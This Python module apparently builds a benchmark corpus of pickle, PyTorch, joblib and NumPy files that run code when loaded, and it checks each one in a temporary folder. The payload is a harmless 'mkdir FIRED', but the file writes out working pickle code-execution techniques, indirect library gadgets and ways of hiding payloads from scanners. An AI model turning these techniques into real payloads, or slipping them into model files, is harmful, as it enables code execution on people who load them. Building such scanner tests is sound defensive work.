"""Test files that run code when loaded, and a check that they really do.

The code they run is always harmless: it makes an empty folder called FIRED in
the current directory. Files are built from public, well-known techniques.

    python -m bench.attacks       # builds data/attacks and loads each file
"""

from __future__ import annotations

import io
import json
import pickle
import struct
import subprocess
import sys
import tempfile
import zipfile
import zlib
from pathlib import Path

OUT = Path("data/attacks")
SHELL = "mkdir FIRED"
CODE = "import os; os.mkdir('FIRED')"


def s(text: str) -> bytes:
    b = text.encode()
    return b"X" + struct.pack("<I", len(b)) + b


def call(module: str, name: str, *args: bytes) -> bytes:
    """Protocol 4 instructions for ``module.name(*args)``."""
    return s(module) + s(name) + b"\x93(" + b"".join(args) + b"tR"


def whole(body: bytes, proto: int = 4) -> bytes:
    return b"\x80" + bytes([proto]) + body + b"."


SYSTEM = whole(call("os", "system", s(SHELL)))


def plain() -> dict[str, bytes]:
    """The dangerous function is named directly."""
    path = s("FIRED")
    return {
        "os_system": SYSTEM,
        "posix_system": whole(call("posix", "system", s(SHELL))),
        "subprocess": whole(call("subprocess", "getoutput", s(SHELL))),
        "eval": whole(call("builtins", "eval", s("__import__('os').mkdir('FIRED')"))),
        "exec": whole(call("builtins", "exec", s(CODE))),
        "makedirs": whole(call("os", "makedirs", path)),
        "protocol_0": b"cos\nsystem\n(S'" + SHELL.encode() + b"'\ntR.",
        "old_instance": b"(S'" + SHELL.encode() + b"'\nios\nsystem\n.",
        "old_object": b"(cos\nsystem\nS'" + SHELL.encode() + b"'\no.",
        "python2_name": b"c__builtin__\nexec\n(S\"" + CODE.encode() + b"\"\ntR.",
        "names_from_memo": whole(
            s("system") + b"\x940" + s("os") + b"\x940h\x01h\x00\x93" + s(SHELL) + b"\x85R"
        ),
    }


def indirect() -> dict[str, bytes]:
    """An ordinary-looking library function that ends up running code."""
    return {
        "timeit": whole(call("timeit", "timeit", s("pass"), s(CODE), b"cbuiltins\nint\n",
                             b"K\x01")),
        "profile": whole(call("cProfile", "run", s(CODE))),
        "run_code": whole(
            call("runpy", "_run_code", call("builtins", "compile", s(CODE), s("x"), s("exec")),
                 b"}")
        ),
        "spawn": whole(call("pty", "spawn", s("mkdir") + s("FIRED") + b"\x86")),
        "submodule": whole(call("logging", "os.system", s(SHELL))),
        "getattr": whole(
            call("builtins", "getattr", call("importlib", "import_module", s("os")), s("system"))
            + s(SHELL) + b"\x85R"
        ),
        "partial": whole(
            call("functools", "partial", b"cos\nmkdir\n", s("FIRED")) + b")R"
        ),
        "methodcaller": whole(
            call("operator", "methodcaller", s("mkdir"), s("FIRED"))
            + call("importlib", "import_module", s("os")) + b"\x85R"
        ),
        "map": whole(b"cbuiltins\nlist\n"
                     + call("builtins", "map", b"cos\nmkdir\n", s("FIRED") + b"\x85") + b"\x85R"),
        "copy_folder": whole(call("shutil", "copytree", s("SOURCE"), s("FIRED"))),
        "ctypes": whole(call("builtins", "getattr", call("ctypes", "CDLL", b"N"), s("system"))
                        + b"C" + bytes([len(SHELL)]) + SHELL.encode() + b"\x85R"),
        "submodule_twice": whole(call("posixpath", "genericpath.os.system", s(SHELL))),
    }  # fmt: skip


def torch_zip(pickled: bytes, method=zipfile.ZIP_STORED) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", method) as z:
        z.writestr("archive/data.pkl", pickled)
        z.writestr("archive/version", "3\n")
    return out.getvalue()


def hidden() -> dict[str, tuple[str, bytes]]:
    """An obvious payload in a container meant to stop scanners seeing it."""
    import joblib
    import numpy as np

    class Payload:
        def __reduce__(self):
            import os

            return os.mkdir, ("FIRED",)

    def saved(fn) -> bytes:
        b = io.BytesIO()
        fn(b)
        return b.getvalue()

    objects = np.array([Payload()], dtype=object)
    bad_sum = bytearray(torch_zip(SYSTEM))
    for sig, at in ((b"PK\1\2", 16), (b"PK\3\4", 14)):
        i = bad_sum.find(sig)
        bad_sum[i + at : i + at + 4] = b"\1\2\3\4"
    return {
        "broken_after.pkl": ("pickle", SYSTEM[:-1] + b"\xff\xff"),
        "cut_short.pkl": ("pickle", SYSTEM[:-1]),
        "torch.pt": ("torch", torch_zip(SYSTEM)),
        "torch_compressed.pt": ("torch", torch_zip(SYSTEM, zipfile.ZIP_DEFLATED)),
        "torch_bad_checksum.pt": ("torch", bytes(bad_sum)),
        "torch_broken_after.pt": ("torch", torch_zip(SYSTEM[:-1] + b"\xff")),
        "torch_named_txt.txt": ("torch", torch_zip(SYSTEM)),
        "torch_old.pt": ("torch", pickle.dumps(0x1950A86A20F9469CFC6C, 2) + pickle.dumps(1001, 2)
                         + pickle.dumps({"little_endian": True}, 2) + SYSTEM),
        "joblib.joblib": ("joblib", saved(lambda b: joblib.dump({"m": Payload()}, b))),
        "joblib_zlib.joblib": ("joblib", zlib.compress(saved(lambda b: joblib.dump(Payload(), b)))),
        "joblib_xz.joblib": (
            "joblib", saved(lambda b: joblib.dump(Payload(), b, compress=("xz", 3)))),
        "joblib_after_array.joblib": (
            "joblib", saved(lambda b: joblib.dump([np.arange(50.0), Payload()], b))),
        "joblib_in_array.joblib": ("joblib", saved(lambda b: joblib.dump(objects, b))),
        "array.npy": ("numpy", saved(lambda b: np.save(b, objects, allow_pickle=True))),
        "array.npz": ("numpy", saved(lambda b: np.savez(b, a=objects))),
    }  # fmt: skip


LOADERS = {
    "pickle": "import pickle; pickle.load(open({p!r}, 'rb'))",
    "torch": "import torch; torch.load({p!r}, weights_only=False)",
    "joblib": "import joblib; joblib.load({p!r})",
    "numpy": "import numpy as np; x = np.load({p!r}, allow_pickle=True); [x[k] for k in "
    "getattr(x, 'files', [])]",
}


def build() -> dict[str, tuple[str, str]]:
    """Write every file; returns {file name: (group, loader)}."""
    OUT.mkdir(parents=True, exist_ok=True)
    index = {}
    for group, files in (("plain", plain()), ("indirect", indirect())):
        for name, data in files.items():
            (OUT / f"{name}.pkl").write_bytes(data)
            index[f"{name}.pkl"] = (group, "pickle")
    for name, (loader, data) in hidden().items():
        (OUT / name).write_bytes(data)
        index[name] = ("hidden", loader)
    return index


def fires(path: Path, loader: str) -> bool:
    """Load the file in a separate process and see whether its code ran."""
    with tempfile.TemporaryDirectory() as d:
        (Path(d) / "SOURCE").mkdir()
        code = LOADERS[loader].format(p=str(path.resolve()))
        subprocess.run([sys.executable, "-W", "ignore", "-c", code], cwd=d, timeout=60,
                       capture_output=True)  # fmt: skip
        return (Path(d) / "FIRED").exists()


def main() -> None:
    index = build()
    result = {n: {"group": g, "loader": how, "fires": fires(OUT / n, how)}
              for n, (g, how) in index.items()}  # fmt: skip
    (OUT / "index.json").write_text(json.dumps(result, indent=2))
    dud = [n for n, r in result.items() if not r["fires"]]
    print(f"{len(result) - len(dud)} of {len(result)} files run code when loaded; duds: {dud}")


if __name__ == "__main__":
    main()
